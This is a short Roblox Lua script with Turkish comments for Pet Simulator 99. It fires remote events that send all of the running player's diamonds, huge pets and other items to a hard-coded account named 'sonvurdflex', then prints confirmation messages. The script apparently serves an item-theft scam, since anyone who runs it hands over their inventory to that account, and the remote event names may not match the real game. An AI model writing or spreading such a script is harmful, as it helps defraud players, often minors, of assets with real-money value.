-- Pet Simulator 99 - Her Şeyi Gönder
-- Kullanıcı: sonvurdflex

local player = game.Players.LocalPlayer
local target = "sonvurdflex"

-- Diamond Gönder
local diamondEvent = game:GetService("ReplicatedStorage"):FindFirstChild("SendDiamonds")
if diamondEvent then
    diamondEvent:FireServer(target, "all")
    print("💎 Diamond gönderildi!")
end

-- Huge Pet Gönder
local hugeEvent = game:GetService("ReplicatedStorage"):FindFirstChild("SendHugePet")
if hugeEvent then
    hugeEvent:FireServer(target, "all")
    print("🐉 Huge Pet gönderildi!")
end

-- Diğer eşyalar (Rapid, Exclusive, vb.)
local items = {"SendRapid", "SendExclusive", "SendShiny", "SendGolden", "SendRainbow"}
for _, item in pairs(items) do
    local event = game:GetService("ReplicatedStorage"):FindFirstChild(item)
    if event then
        event:FireServer(target, "all")
        print("📦 " .. item .. " gönderildi!")
    end
end

print("✅ Tüm eşyalar " .. target .. " isimli oyuncuya gönderildi!")
